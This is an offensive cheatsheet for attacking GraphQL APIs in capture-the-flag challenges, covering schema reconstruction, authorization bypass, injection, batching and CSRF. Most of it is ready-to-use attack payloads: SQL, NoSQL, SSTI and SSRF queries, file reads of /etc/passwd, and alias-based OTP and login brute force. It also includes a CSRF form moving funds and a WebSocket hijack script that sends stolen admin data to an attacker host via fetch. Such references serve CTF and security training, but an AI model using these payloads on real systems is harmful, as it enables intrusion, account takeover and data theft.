# GraphQL — Hard CTF Web Cheatsheet

> One endpoint, one body, infinite attack surface. CTF reality: GraphQL bugs are rarely "GraphQL bugs" — they're classic web bugs (IDOR, SQLi, SSRF, XXE, auth-bypass) reached through a query language that **bypasses every WAF rule written for REST**.
> Hard CTF GraphQL = introspection disabled + persisted queries + Apollo Federation + custom directives + WebSocket-only subscriptions. Optimize for schema reconstruction + authz holes.

---

## 0. The CTF mental model (read this first)

A GraphQL challenge has 5 walls:

1. **Surface wall** — is there a GraphQL endpoint? (Where? `/graphql`, `/api/graphql`, `/v1/graphql`, `/query`, `/gql`, header-based, WebSocket-only.)
2. **Schema wall** — can you read the schema? (Introspection on / off / partial; field-suggestion oracle; persisted queries only.)
3. **Authz wall** — for each field/mutation: who can call it? (Public, authenticated, admin, role-based, owner-only.) Most bugs live here.
4. **Injection wall** — when an arg flows to a sink (DB query, command, URL fetcher, template, eval), the sink class becomes the bug.
5. **Transport wall** — POST/GET/WebSocket/multipart upload/persisted query — each has its own bypass surface (CSRF, cache poison, smuggling).

Easy CTF = wall 2 open + wall 3 obvious. Hard CTF = walls 2+3+4 stacked with WAF in front.

### Signals it's a GraphQL challenge

- Endpoint `/graphql`, `/graphiql`, `/playground`, `/altair`, `/voyager`, `/api/graphql`, `/v1/graphql`, `/gql`, `/query`, `/subscriptions`, `/relay`.
- POST with `Content-Type: application/json` and body `{"query":"..."}`.
- 400 errors mentioning `"Syntax Error"`, `"Cannot query field"`, `"Did you mean"`, `"Field X must have selections"`.
- JS bundle imports `apollo-client`, `@apollo/client`, `relay`, `urql`, `graphql-request`.
- Header `apollo-require-preflight: true` or `apollographql-client-name`.
- `Content-Type: application/graphql-response+json`.
- WebSocket subprotocol `graphql-ws` or `graphql-transport-ws`.
- "GraphQL Playground" / "GraphiQL" / "Altair" / "Banana Cake Pop" interfaces.

### Identification — quick probes

Send a malformed query to every candidate endpoint:

```http
POST /graphql HTTP/1.1
Content-Type: application/json

{"query":"{__typename}"}
```

Expected:
- `200 OK` with `{"data":{"__typename":"Query"}}` → GraphQL confirmed, root type leaked.
- `400` with `"Syntax Error"` etc → GraphQL behind hardening.
- `404` → wrong endpoint, try next.

---

## 1. Endpoint discovery

### 1.1 Common paths

```
/graphql
/graphiql
/api/graphql
/api/v1/graphql
/api/v2/graphql
/v1/graphql
/v2/graphql
/v3/graphql
/v4/graphql
/query
/queries
/gql
/api/gql
/playground
/altair
/voyager
/explorer
/console
/subscriptions
/relay
/mutate
/graphql.php
/index.php?graphql
/api/index.php?graphql
/admin/graphql
/internal/graphql
/private/graphql
/_graphql
/graphql/v1
/graphql/v2
/graphql-server
/api/graphql/proxy
/.well-known/graphql
/graphql-public-misconfiguration
/api/explorer
```

Brute-force with ffuf using a GraphQL-paths wordlist; SecLists has one (`Discovery/Web-Content/graphql.txt`).

### 1.2 Endpoint hunters

- **graphw00f**: `python3 graphw00f.py -t https://target.com -d` — detects GraphQL + identifies the server implementation.
- **gql-wordlist** via ffuf:

```
ffuf -u https://target.com/FUZZ -w graphql-paths.txt -mc 200,400,405
```

### 1.3 Methods to test per endpoint

```http
GET /graphql?query={__typename}
POST /graphql                 application/json
POST /graphql                 application/graphql
POST /graphql                 application/x-www-form-urlencoded   query=...
POST /graphql                 multipart/form-data (file-upload spec)
```

Each one may have different auth/CSRF/cache properties (see §15, §16).

---

## 2. Server fingerprinting (graphw00f)

Knowing the implementation tells you which quirks/bypasses apply.

| Implementation     | Language    | Fingerprint                                                         |
|--------------------|-------------|---------------------------------------------------------------------|
| **Apollo**         | Node        | `"Apollo Server"` in error; trailing `,` tolerant; `__schema` queryable from intro |
| **GraphQL Yoga**   | Node        | error class `GraphQLError` + `code: GRAPHQL_PARSE_FAILED`           |
| **Express GraphQL**| Node        | thin wrapper of `graphql-js`                                        |
| **Hasura**         | Haskell     | header `x-hasura-*` matters; `/v1/graphql` + `/v1/metadata`         |
| **Graphene**       | Python      | error messages with Python-y stacks                                 |
| **Strawberry**     | Python      | modern Py — extension errors mention `strawberry`                   |
| **Ariadne**        | Python      | `ariadne` in stack                                                   |
| **gqlgen**         | Go          | error format `code: "GRAPHQL_VALIDATION_FAILED"`                    |
| **Juniper**        | Rust        | error class `Juniper`                                                |
| **async-graphql**  | Rust        | error class with `extensions: {code}`                                |
| **Lacinia**        | Clojure     | distinctive Lacinia error format                                    |
| **Sangria**        | Scala       | `sangria` in error                                                   |
| **graphql-ruby**   | Ruby        | error fields `extensions.code`; Rails stack traces                  |
| **graphql-java**   | Java        | `graphql.GraphQLException`; Spring stack                            |
| **HotChocolate**   | .NET        | "HotChocolate" in error; `Banana Cake Pop` playground               |
| **Caliban**        | Scala       | rare; specific error format                                          |
| **WPGraphQL**      | WordPress   | path `/index.php?graphql=`; WPGraphQL-specific types                |
| **Magento GraphQL**| PHP         | `/graphql` on Magento 2; Magento types in schema                   |
| **Shopify Storefront/Admin** | Ruby | Shopify-specific types                                              |

### 2.1 Detection probes

Send these and read errors:

```graphql
query { __typename @example }                        # custom directive
query @skip { __typename }                            # malformed directive
query { __typename(test:1) }                         # unexpected arg
query { foobar }                                      # unknown field — error format reveals
query { __schema(test:1) { __typename } }            # introspection probe with arg
```

Each implementation phrases errors differently.

### 2.2 graphw00f one-liner

```
python3 graphw00f.py -f -d -t https://target.com/graphql
```

Returns server name + GraphQL-spec compliance level + known-vuln list.

---

## 3. Introspection — full schema dump ⭐⭐⭐

The single most valuable read. If on → you win 50% of the challenge.

### 3.1 Quick test

```graphql
{ __schema { types { name } } }
```

If 200 + types list → introspection on.

### 3.2 Full introspection query (the canonical one)

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args { ...InputValue }
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args { ...InputValue }
    type { ...TypeRef }
    isDeprecated
    deprecationReason
  }
  inputFields { ...InputValue }
  interfaces { ...TypeRef }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes { ...TypeRef }
}

fragment InputValue on __InputValue {
  name
  description
  type { ...TypeRef }
  defaultValue
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType { kind name }
            }
          }
        }
      }
    }
  }
}
```

Save the JSON response → feed to **graphql-voyager** (visualizer) or **graphql-introspect** (turns JSON back into SDL).

### 3.3 Visualize the schema

```
# convert __schema JSON → SDL
npx get-graphql-schema-from-introspection introspection.json > schema.graphql

# explore visually
# open https://ivangoncharov.github.io/graphql-voyager/  and paste introspection
```

### 3.4 Quick-look queries (when full intro is heavy)

```graphql
{ __schema { queryType { fields { name args { name type { name kind ofType { name } } } } } } }
{ __schema { mutationType { fields { name args { name type { name } } } } } }
{ __schema { types { name fields { name } } } }
{ __type(name: "User") { fields { name type { name } } } }
```

The last one is gold when intro is partially blocked — you can still query individual types.

---

## 4. Introspection-disabled bypasses (when `__schema` is denied) ⭐⭐⭐

This is where hard CTF GraphQL lives. Multiple oracles work even with introspection off:

### 4.1 Field-suggestion oracle

GraphQL servers helpfully suggest field names on misspellings:

```graphql
{ user(id:1) { emial } }
```

Response: `"Cannot query field \"emial\" on type \"User\". Did you mean \"email\"?"`

Brute-force every alpha char:

```graphql
{ user(id:1) { a } }   → did you mean "address"?
{ user(id:1) { b } }   → did you mean "birthday"?
...
```

Tool: **clairvoyance** automates this.

```
clairvoyance -o schema.json -w wordlist.txt https://target.com/graphql
```

`wordlist.txt` = SecLists/Discovery/Web-Content/graphql-wordlist.txt or custom.

### 4.2 Type-name oracle

```graphql
{ __type(name: "User") { name } }
```

If returns `{"data":{"__type":{"name":"User"}}}` → type exists. Brute-force type names.

### 4.3 Error-message oracle for arg names

```graphql
{ user(idx:1) { id } }
```

→ `"Unknown argument \"idx\" on field \"user\". Did you mean \"id\"?"` — leaks valid arg names.

### 4.4 Type-coercion error oracle

```graphql
{ user(id: "abc") { id } }
```

→ `"Expected type Int, found \"abc\"."` — leaks expected types.

```graphql
{ user(id: 1.5) { id } }
{ user(id: true) { id } }
{ user(id: null) { id } }
{ user(id: {a:1}) { id } }
```

Each error tells you whether arg expects scalar / int / boolean / object.

### 4.5 Enum-value oracle

```graphql
{ posts(status: "FOO") { id } }
```

→ `"Expected type PostStatus, found \"FOO\". Did you mean \"PUBLISHED\"?"` — leaks enum members.

### 4.6 InputObject field oracle

```graphql
mutation { updateUser(input: { foo: "x" }) { id } }
```

→ `"Field \"foo\" is not defined by type UserUpdateInput. Did you mean \"name\"?"`.

### 4.7 Operation-name oracle

```graphql
query Foo @skip { user { id } }
```

Some servers leak directive names on misuse: `"Unknown directive @skip. Did you mean @include?"`.

### 4.8 Disabled introspection but `__schema` partially works

Some servers block `__schema` at root but leave `__type` queryable inside other types. Test individually.

### 4.9 Persisted-only query bypass

If only persisted queries are allowed (no ad-hoc), see §20.

---

## 5. Authorization bugs — the CTF jackpot ⭐⭐⭐

Most paid bugs in real-world GraphQL = authz bugs. CTF mirrors this.

### 5.1 IDOR via query args

```graphql
{ user(id: 1) { email password } }
{ user(id: 2) { email password } }
...
{ user(id: <yours>) { email password } }   ← baseline
{ user(id: 1) { email password } }          ← someone else's
```

Increment id. If any field returns another user's data → IDOR.

### 5.2 IDOR via mutation args

```graphql
mutation { updateUser(id: 1, email: "atk@x.com") { id email } }
```

Change `id` to another user's. If updates → IDOR write.

### 5.3 Field-level authz (BFLA — Broken Function-Level Authorization)

```graphql
{ users { id email role } }               # admin-only field?
{ user(id: 1) { passwordHash } }          # field exists but should be admin-only?
mutation { deleteUser(id: 1) { id } }     # admin mutation but accessible to user?
```

Even if entry is restricted, **individual fields** may not be. Read every field your role *shouldn't* see.

### 5.4 Mass assignment via mutation

```graphql
mutation {
  updateUser(input: {
    id: 1,
    name: "test",
    role: "ADMIN",        ← does the server allow it?
    isAdmin: true,
    verified: true,
    credits: 999999
  }) { id role isAdmin }
}
```

Throw every "sensitive" field into the input. If it persists → privilege escalation.

### 5.5 Nested-query authz bypass

```graphql
{ me { friends { email phone } } }
```

You can't query `/user/X` directly — but `me.friends.X` may not check authz on the *nested* `email`/`phone`.

### 5.6 Authz-via-mutation-side-effect

```graphql
mutation {
  createComment(postId: 1, text: "x") { id author { email passwordHash } }
}
```

Mutation creates a benign comment, but its `author` selection exposes admin fields without checking authz.

### 5.7 The "argument doesn't matter" trick

```graphql
{ user(id: 1) { id } }                    # blocked: "forbidden"
{ user(id: 1) { __typename } }            # allowed?
{ user(id: 1) { id @skip(if: true) } }    # the @skip-trick
```

If the authz check is on field-existence not field-resolution, `@skip` makes the field a no-op and may bypass.

### 5.8 Federation gateway bypass

In Apollo Federation, multiple subgraph services aggregate. The gateway may auth, but a subgraph may be reachable directly:

```
GET /graphql                  ← gateway, authenticated
GET /accounts/graphql         ← subgraph, NO AUTH
GET /products/graphql         ← subgraph, NO AUTH
```

Find subgraph URLs (often in JS bundle, env, or via gateway error messages mentioning `serviceUrl`).

### 5.9 Internal-only fields exposed

Look for fields named `__internal*`, `_*`, `debug*`, `admin*`, `unsafe*`, `raw*`.

---

## 6. Injection chains (the high-impact)

Whenever an arg is forwarded to a database/command/URL/template, it inherits that class's injection.

### 6.1 SQL injection via GraphQL arg

```graphql
{ users(filter: "name='admin'") { id email } }
{ users(filter: "1=1 OR 1=1--") { id email } }
{ users(sort: "id; SELECT pg_sleep(5)--") { id } }
```

When arg is concatenated into SQL → classic SQLi. Free-text sort/filter args are biggest targets. (See **sql-injection.md** §3 + ORM order-by injection.)

### 6.2 NoSQL injection (MongoDB-backed GraphQL)

```graphql
{ users(filter: { name: { $ne: "" } }) { id email } }
{ users(filter: { name: { $regex: "^a" } }) { id email } }
{ users(filter: { $where: "sleep(5000)||true" }) { id } }
```

Apollo + Mongoose often passes raw filter dicts → operator injection. (See sql-injection.md PART B.)

### 6.3 Command injection via arg

```graphql
mutation { runReport(format: "csv;id") { url } }
mutation { resolveDNS(host: "x;curl atk.com") { result } }
```

### 6.4 SSRF via URL arg

```graphql
mutation { importFeed(url: "http://169.254.169.254/latest/meta-data/") { id } }
mutation { fetchAvatar(url: "file:///etc/passwd") { url } }
{ urlPreview(url: "http://localhost:8080/admin") { title } }
```

(See ssrf.md §7 cloud metadata.)

### 6.5 SSTI via template arg

```graphql
mutation { renderEmail(template: "{{7*7}}") { html } }
mutation { generatePDF(content: "{{config['SECRET_KEY']}}") { url } }
```

(See ssti.md.)

### 6.6 XXE via XML arg

```graphql
mutation { importSAML(xml: "<?xml...<!DOCTYPE...&xxe;...") { id } }
```

(See xxe.md.)

### 6.7 LFI / path traversal via filename arg

```graphql
{ downloadFile(name: "../../../../etc/passwd") { content } }
mutation { upload(filename: "../../../../etc/passwd") { id } }
```

### 6.8 GraphQL → eval (the rare jackpot)

When server uses `eval`/`new Function`/`vm.runInThisContext` on an arg:

```graphql
mutation { compile(expr: "return process.mainModule.require('child_process').execSync('id').toString()") { result } }
```

### 6.9 Type-coercion injection

Send the wrong type to confuse the parser:

```graphql
{ user(id: 1) { ... } }           # expected
{ user(id: "1 OR 1=1--") { ... } }
{ user(id: [1,2,3]) { ... } }
{ user(id: {sub: "1"}) { ... } }
```

If the arg is forwarded as-is to a string-typed DB column → injection.

---

## 7. Batching attacks ⭐⭐

GraphQL allows multiple queries in one HTTP request — bypasses rate limits *per-request*.

### 7.1 Query batching (array form)

```http
POST /graphql
Content-Type: application/json

[
  {"query":"mutation{ login(user:\"admin\", pass:\"a\") { token } }"},
  {"query":"mutation{ login(user:\"admin\", pass:\"b\") { token } }"},
  {"query":"mutation{ login(user:\"admin\", pass:\"c\") { token } }"},
  ...1000...
]
```

If rate-limiter counts HTTP requests → 1000-attempt login in 1 HTTP request → bypass.

### 7.2 Operation-name batching

```http
POST /graphql

{"query":"
  query a { user(id:1){email} }
  query b { user(id:2){email} }
  query c { user(id:3){email} }
", "operationName":null}
```

Many servers accept "anonymous batched" — executes all. Sometimes only `operationName` selects one.

### 7.3 Alias batching (most common bypass) — see §8

### 7.4 Tools

- **BatchQL** — automates batch-attack detection.
- **gql-batch** — Burp extension.

---

## 8. Alias attacks (rate-limit + auth bypass) ⭐⭐⭐

Multiple aliases of the same field run in one query:

```graphql
{
  a1: user(id: 1) { email }
  a2: user(id: 2) { email }
  a3: user(id: 3) { email }
  ...
  a1000: user(id: 1000) { email }
}
```

1 HTTP request → 1000 user lookups. Rate-limit-per-request defeated.

### 8.1 Brute-force login via aliases

```graphql
mutation {
  a: login(user:"admin", pass:"password") { token }
  b: login(user:"admin", pass:"123456") { token }
  c: login(user:"admin", pass:"admin") { token }
  ...
}
```

### 8.2 2FA brute-force via aliases

```graphql
mutation {
  a: verifyOTP(code: "000000") { success }
  b: verifyOTP(code: "000001") { success }
  c: verifyOTP(code: "000002") { success }
  ...                                  # 999999 in one request
}
```

If rate-limit ≠ alias-aware → 6-digit OTP cracked in seconds.

### 8.3 Mass IDOR via aliases

```graphql
{
  u1: user(id:1)  { email }
  u2: user(id:2)  { email }
  u3: user(id:3)  { email }
  ...
}
```

### 8.4 Tools

- **graphql-cop** detects alias rate-limit bugs.
- **InQL** Burp ext can generate alias-spam payloads.

---

## 9. Directive overloading / cycle DoS ⭐

### 9.1 Directive overloading

Spam `@skip` / `@include` directives:

```graphql
{ user(id:1) @a @a @a @a @a @a @a @a @a @a @a @a @a ... { id } }
```

Or:

```graphql
{ __typename @skip(if:false) @skip(if:false) @skip(if:false) ...×10000 }
```

Some servers process every directive — DoS (out of scope for CTF, but useful as a server-fingerprint signal).

### 9.2 Cyclic queries (depth DoS)

```graphql
query maliciousCycle {
  user(id:1) {
    posts {
      author {
        posts {
          author {
            posts {
              author { posts { author { ... } } }
            }
          }
        }
      }
    }
  }
}
```

If `depthLimit` middleware is absent → response explodes → DoS or server-side bug exposed.

### 9.3 Field duplication

```graphql
{ user(id:1) { id id id id id ... ×1000000 } }
```

Worth checking for query complexity bugs (CTF: hint at validation gap).

---

## 10. CSRF on GraphQL ⭐⭐

If server accepts `Content-Type: application/x-www-form-urlencoded` or `multipart/form-data` for GraphQL, you can CSRF it from a cross-origin form (browser sends cookies + bypasses preflight).

### 10.1 Detection

```http
POST /graphql
Content-Type: application/x-www-form-urlencoded

query=mutation{deleteAccount}
```

If server processes → CSRF possible. (Most servers require `application/json`, which triggers CORS preflight.)

### 10.2 GET CSRF

```
GET /graphql?query=mutation{deleteAccount}
```

If mutation runs via GET → click-CSRF (no JS, just `<a href>`). Surprisingly common — Apollo allows GET by default for queries; some servers extend to mutations.

### 10.3 Form-based CSRF PoC

```html
<form action="https://target.com/graphql" method="POST" enctype="text/plain">
  <input name='{"query":"mutation{transferFunds(to:"atk",amount:9999)}","variables":{"a":"' value='"}}'>
</form>
<script>document.forms[0].submit()</script>
```

Trick: `enctype="text/plain"` lets the body be raw text but disguises as a form; combined with the input name carefully shaped to make valid JSON.

### 10.4 Apollo CSRF token bypass

Apollo Server enforces `apollo-require-preflight: true` header for non-trivial CSRF protection — without it, mutations from cross-origin forms work.

### 10.5 CORS misconfig + CSRF

```
Origin: https://attacker.com
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
```

Misconfigured CORS → `fetch` from attacker.com runs GraphQL with cookies → full ATO via mutations.

---

## 11. Cache poisoning via GraphQL ⭐⭐

When GraphQL accepts GET (`?query=...`), CDNs may cache the response. Two attacks:

### 11.1 Cache poisoning of public data

```
GET /graphql?query={products{id,name}}
```

Cached. If a header you control (e.g. `X-Forwarded-Host`) influences a redirect inside `products`, you poison every visitor. (See **cache-attacks.md** §29 archetype 9.)

### 11.2 Cache deception of private data

```
GET /graphql?query={me{email,token}}.css
```

If CDN caches `.css` and origin still returns JSON → admin's `me` cached at `.css` URL → you read it.

### 11.3 Persisted-query cache

When Apollo APQ is used (`?extensions={persistedQuery:...}`), CDN caches by hash. If hash collisions are possible → cross-user pollution.

---

## 12. Mutation chains for privilege escalation

### 12.1 Find every mutation

```graphql
{ __schema { mutationType { fields { name args { name type { name } } } } } }
```

(Or use clairvoyance if intro is off.)

### 12.2 Test each one as your role

For each `mutation`:
- Does it run? (200 vs forbidden.)
- Does it accept admin-style args? (`role`, `isAdmin`, `verified`, `credits`.)
- Does it have a `force`, `skipValidation`, `internal`, `_test` arg?

### 12.3 Chain

```
1. Self-register normal user.
2. updateUser(id:self, role:"ADMIN") — if mass assignment works → admin.
3. Or: createInvite(role:"ADMIN") → accept → admin.
4. Or: assumeRole(target:1) — if exists at all → instant ATO.
```

### 12.4 Stealthy field-rename trick

```graphql
mutation {
  updateUser(input: {
    id: 1
    email: "atk@x.com"
    role: "admin"
  }) {
    id role
  }
}
```

If server uses GraphQL input directly as DB write payload (Mongoose, Sequelize, Prisma raw) and only validates known fields with strict-schema OFF → mass-assignment escalates.

---

## 13. Subscriptions (WebSocket) ⭐

GraphQL subscriptions run over WebSockets. Two common subprotocols:

- `graphql-ws` (deprecated, used by `subscriptions-transport-ws`)
- `graphql-transport-ws` (new, used by `graphql-ws` package)

### 13.1 Establish connection

```javascript
const ws = new WebSocket("wss://target.com/graphql", "graphql-transport-ws");
ws.onopen = () => ws.send(JSON.stringify({type:"connection_init", payload:{Authorization:"Bearer ..."}}));
ws.onmessage = e => console.log(e.data);
```

### 13.2 Subscribe

```json
{
  "id": "1",
  "type": "subscribe",
  "payload": {
    "query": "subscription { newMessage { id text author { email } } }"
  }
}
```

### 13.3 Common bugs

- **Auth bypass via WS**: HTTP auth middleware doesn't apply to WS handshake → unauthenticated subscriptions allowed.
- **Subscription to admin events** without role check.
- **Subscription accepts variables that flow to DB** → SQLi via WS.
- **`connection_init` payload not validated** → arbitrary roles claimed.

### 13.4 Hijack via missing same-origin check (WebSocket CSRF)

WebSockets don't enforce same-origin by default. If subscription endpoint accepts WS without `Sec-Fetch-Site` check:

```html
<script>
const ws = new WebSocket("wss://target.com/graphql","graphql-transport-ws");
ws.onopen = ()=> {
  ws.send(JSON.stringify({type:"connection_init",payload:{}}));
  ws.send(JSON.stringify({id:"1",type:"subscribe",payload:{query:"subscription{adminEvents{data}}"}}));
};
ws.onmessage = e => fetch("http://atk.com/?"+btoa(e.data));
</script>
```

Victim visits attacker page → cookies sent with WS handshake → attacker exfils admin's subscription stream.

---

## 14. File upload via multipart spec ⭐

GraphQL multipart spec — common in Apollo + Yoga.

```http
POST /graphql HTTP/1.1
Content-Type: multipart/form-data; boundary=---x

---x
Content-Disposition: form-data; name="operations"

{"query":"mutation($file:Upload!){upload(file:$file){url}}","variables":{"file":null}}
---x
Content-Disposition: form-data; name="map"

{"0":["variables.file"]}
---x
Content-Disposition: form-data; name="0"; filename="x.svg"
Content-Type: image/svg+xml

<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg>...</svg>
---x--
```

→ SVG XXE through GraphQL upload (see xxe.md §8). Same for path-traversal filenames, polyglot uploads.

### 14.1 Filename traversal

```
filename="../../../../../var/www/html/s.php"
filename="../../../../../etc/cron.d/x"
```

### 14.2 MIME confusion

Upload a `.php` with `Content-Type: image/png`. Some servers trust MIME.

---

## 15. Persisted queries / APQ bypass ⭐⭐

Apollo Persisted Queries: only allow queries whose SHA-256 hash is whitelisted.

### 15.1 Whitelist-bypass via APQ "first-request"

Apollo's "automatic" PQ:
1. Client sends `{extensions:{persistedQuery:{version:1,sha256Hash:"X"}}}` — server returns `PersistedQueryNotFound`.
2. Client retries with full `query` + hash → server caches the mapping.
3. Subsequent requests use only hash.

If the server is in "automatic" mode (`automaticPersistedQueries: true`), step 2 still accepts arbitrary queries → no whitelist enforcement.

```
POST /graphql
{
  "query":"mutation{deleteEveryone}",
  "extensions":{"persistedQuery":{"version":1,"sha256Hash":"<correct sha256 of the query>"}}
}
```

If the server stores it → APQ "protection" is just a cache → bypassed.

### 15.2 Persisted-only servers

If strict (no ad-hoc allowed), find the JS bundle:

- Apollo client bundles often include the full query map in JS chunks.
- Or, read source/network for `gql\`` template literals.

Then replay them with modified variables.

### 15.3 Hash collision (theoretical)

SHA-256 is collision-resistant, but APQ has been bypassed via:
- `:undefined` JSON injection.
- `query` field sent alongside hash; some servers prefer `query`.
- Server-side cache poison (one user's `query`-with-hash poisons another user's hash → cross-user data).

---

## 16. Apollo Federation specific attacks ⭐⭐

Federation = multiple subgraphs combined by a gateway. Each subgraph is itself a GraphQL server.

### 16.1 Reach subgraphs directly

```
GET /graphql            ← gateway
GET /accounts/graphql   ← subgraph 1
GET /products/graphql   ← subgraph 2
```

Subgraphs often have:
- No auth (assume gateway auths).
- Introspection on.
- `_service { sdl }` field that dumps full SDL.

```graphql
{ _service { sdl } }
```

→ full SDL of that subgraph.

### 16.2 Find subgraph URLs

- JS bundle search: `serviceUrl`, `subgraphs`, `subgraph_url`.
- Gateway error: malformed federation directives sometimes leak subgraph URLs in error stacks.
- DNS: subdomains like `accounts.internal.target.com`, `products.target.com`.
- gateway query: `{ __schema { types { name } } }` — types named `_Service`, `_Entity` indicate federation.

### 16.3 `_entities` query

Federation exposes a special `_entities` query:

```graphql
{ _entities(representations: [{__typename:"User", id:1}]) { ... on User { email role } } }
```

Many gateways forget to authz this → cross-subgraph IDOR.

### 16.4 Service-name impersonation

Subgraph SDL extension via `@external` / `@key` lets you "extend" a foreign type. If gateway accepts user-supplied subgraph SDL (rare but seen), you can extend `User { adminFlag: Boolean! @external }` and force gateway to query a malicious "service" you control.

---

## 17. Hasura-specific ⭐⭐

### 17.1 Admin secret

Hasura's `x-hasura-admin-secret` header grants god-mode. Often leaked in JS bundles or env files.

```http
POST /v1/graphql
x-hasura-admin-secret: <secret>
```

→ unrestricted. Check `.env`, GitHub history, JS bundles, `/metadata` endpoint, container env via XXE/LFI/SSRF.

### 17.2 Role headers

```http
x-hasura-role: admin
x-hasura-user-id: 1
```

If Hasura is fronted by an auth-service that sets these headers, you can sometimes set them client-side directly (when JWT secret isn't checked).

### 17.3 Metadata endpoints (no schema needed)

```
GET /v1/metadata
GET /v1/version
GET /v1/config
GET /healthz
GET /console               ← Hasura console exposed
```

`/console` exposed = full schema editor for everyone.

### 17.4 Action injection

Hasura "actions" forward to a webhook. If webhook URL is user-controlled (rare config) → SSRF.

---

## 18. WPGraphQL / Magento / Shopify quirks ⭐

### 18.1 WPGraphQL

- `/index.php?graphql=...` GET works.
- `viewer` query returns logged-in user.
- WPGraphQL JWT plugin vulnerabilities historic.

```graphql
{ users { nodes { username email } } }
{ posts { nodes { author { node { username } } } } }
```

### 18.2 Magento GraphQL

- `/graphql` endpoint.
- `customer` query — auth required.
- `customerOrders` historic info-disclosure bugs.

### 18.3 Shopify (Storefront / Admin)

- Storefront API has strict access tokens.
- Admin API: cookie-based or X-Shopify-Access-Token.
- Field-level scopes — IDOR via `customer(id:)` cross-customer.

---

## 19. Field-suggestion + denylist evasion (specifics)

Some servers add a denylist of field names. Bypass:

- **Aliases**: `{ a: __schema { types { name } } }` — same field via alias.
- **Variables**: passing introspection field via variable wrapped in a fragment.
- **Operation type confusion**: mutation that performs a query side-effect.
- **Trailing colon / whitespace**: `__schema ` (trailing space) — some lexers tokenize as different.

---

## 20. Recent hard-CTF GraphQL archetypes (2023–2026)

What "hard GraphQL" actually looks like in modern HTB / DiceCTF / SekaiCTF / N1CTF / 0CTF / Real-World CTF events:

1. **Introspection off + clairvoyance brute-force** — reconstruct schema from suggestion oracle, then find IDOR.
2. **Alias 6-digit OTP brute-force** in single HTTP request — beat rate limit.
3. **Batched login** with 10k password candidates per request.
4. **Mass-assignment via mutation input** — `role: "ADMIN"` sneaks through Mongoose strict-mode off.
5. **Federation gateway authz** but subgraphs naked → direct `/accounts/graphql` ATO.
6. **Subgraph `_service { sdl }` dump** giving the full schema even when gateway intro is off.
7. **Apollo APQ "automatic" mode** lets arbitrary mutations through despite "persisted-only" config.
8. **NoSQLi via `where`**: `where:{password:{$ne:""}}` returns all users.
9. **SQLi via `sort`/`orderBy`** arg (ORM ORDER BY injection).
10. **SSRF via `urlPreview`/`importFeed`/`fetchAvatar`** arg → IMDS.
11. **XXE via SVG upload through GraphQL multipart spec** → file read.
12. **CSRF via Apollo + `Content-Type: text/plain`** trick → mass-delete mutation cross-origin.
13. **WebSocket subscription auth-bypass** — connection_init payload accepts forged role.
14. **WebSocket subscription cross-origin hijack** — victim visits attacker page → admin events streamed to attacker.
15. **Cache poison via GET-mode GraphQL** — `?query=` cached at CDN, header injection inside poisons.
16. **Cache deception via `?query=...&.css`** — admin's `me` cached, attacker reads.
17. **Hasura `x-hasura-admin-secret` leaked in JS** → full ATO.
18. **GraphQL field suggestion identifies admin-only fields** → BFLA via existing `viewer { secretField }` selection.
19. **Persisted-query bypass**: server preferred `query` over `sha256Hash` when both sent → APQ allowlist defeated.
20. **GraphQL → SSTI**: `template` arg in a mailer mutation rendered by Handlebars/Jinja → RCE.
21. **GraphQL → command injection**: report-generation mutation passes `format` to a shell call.
22. **Deeply nested type cycle**: `{user{posts{author{posts{author{...}}}}}}` triggers a server-side bug or unauthenticated cached page.
23. **Variables-in-fragments smuggle** of restricted args past static analysis middleware.
24. **`@defer`/`@stream` directive** abuse on servers that haven't gated it → unauth data on slow stream.
25. **GraphQL → IDOR via `connection` pagination cursors** — opaque cursors are base64'd JSON containing user IDs; tamper to access other rows.

---

## 21. Tools

| Tool                    | Use                                                                  |
|-------------------------|----------------------------------------------------------------------|
| **graphw00f**           | Detect endpoint + fingerprint server impl.                           |
| **clairvoyance**        | Reconstruct schema via suggestion oracle (intro disabled).           |
| **InQL** (Burp ext)     | Auto-introspect + generate queries; alias-spam builder.              |
| **graphql-cop**         | Audit security misconfigs (intro on, batching, depth, alias, etc.).  |
| **BatchQL**             | Batch-attack discovery.                                              |
| **GraphQL Voyager**     | Visualize schema (paste introspection JSON).                         |
| **Altair / Insomnia / Apollo Sandbox** | Manual querying playgrounds.                          |
| **graphql-introspection-json-to-sdl** | Convert intro JSON → SDL.                              |
| **gql-cli** / **graphql-cli** | CLI clients.                                                    |
| **gqltreebuilder**      | Schema tree visualizer for clairvoyance output.                       |
| **Apollo Studio**       | Reference client; can hit any GraphQL.                               |
| **graphql-armor** docs  | (defense) — knowing what they block tells you what to bypass.        |
| **Burp Param Miner**    | Find hidden headers/CSRF tokens around `/graphql`.                   |
| **Burp Repeater**       | The workhorse.                                                       |
| **PayloadsAllTheThings/GraphQL** | Reference.                                                   |
| **HackTricks /pentesting-web/graphql** | Reference.                                            |

### 21.1 Useful one-liners

```bash
# detect
graphw00f -f -d -t https://target.com/graphql

# brute-force endpoint
ffuf -u https://target.com/FUZZ -w graphql-paths.txt -mc 200,400

# clairvoyance reconstruct schema
clairvoyance -o schema.json -w common-words.txt https://target.com/graphql

# voyager visualize
# open https://ivangoncharov.github.io/graphql-voyager/ and paste intro JSON

# convert intro → SDL
cat intro.json | npx graphql-introspection-json-to-sdl > schema.gql
```

---

## 22. Decision tree (top-down per challenge)

```
Endpoint found? (§1)
├─ NO  → fuzz paths; check JS bundle for /graphql
└─ YES → fingerprint server (§2)
         ↓
         Introspection on? (§3)
         ├─ YES → dump full schema → visualize → look for sensitive fields/mutations
         └─ NO  → suggestion oracle / type oracle / enum oracle (§4) → clairvoyance
                  Subgraphs? → §16.1 try _service{sdl}
         ↓
         Authentication path?
         ├─ Unauth fields exposed → IDOR + BFLA hunt (§5)
         ├─ JWT/session needed → login (or alias-brute-force §8.1)
         ├─ Hasura → check admin-secret leak (§17.1)
         └─ Subgraph reachable → use it (§16.1)
         ↓
